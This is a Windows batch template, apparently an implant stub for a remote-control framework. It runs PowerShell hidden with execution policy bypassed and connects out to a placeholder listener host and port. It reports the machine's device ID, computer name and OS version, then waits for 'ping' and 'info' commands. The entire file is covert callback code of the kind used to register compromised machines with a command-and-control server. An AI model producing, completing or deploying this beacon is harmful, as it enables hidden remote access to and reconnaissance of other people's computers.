@echo off
setlocal
set "H={{LHOST}}"
set "P={{LPORT}}"
set "ID={{DEVICE_ID}}"
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ^
  "$h='%H%';$p=%P%;$id='%ID%';$c=New-Object System.Net.Sockets.TcpClient;$c.NoDelay=$true;$c.Connect($h,$p);$s=$c.GetStream();$r=New-Object System.IO.StreamReader($s);$w=New-Object System.IO.StreamWriter($s);$w.AutoFlush=$true;$w.WriteLine('DEVICE|'+$id+'|Windows|'+$env:COMPUTERNAME+'|'+[Environment]::OSVersion.VersionString+'|0');while(($l=$r.ReadLine()) -ne $null){$l=$l.Trim();if($l -eq 'ping'){$w.WriteLine('PONG')};if($l -eq 'info'){$w.WriteLine('INFO|{\"success\":true,\"platform\":\"windows\"}')}}"
endlocal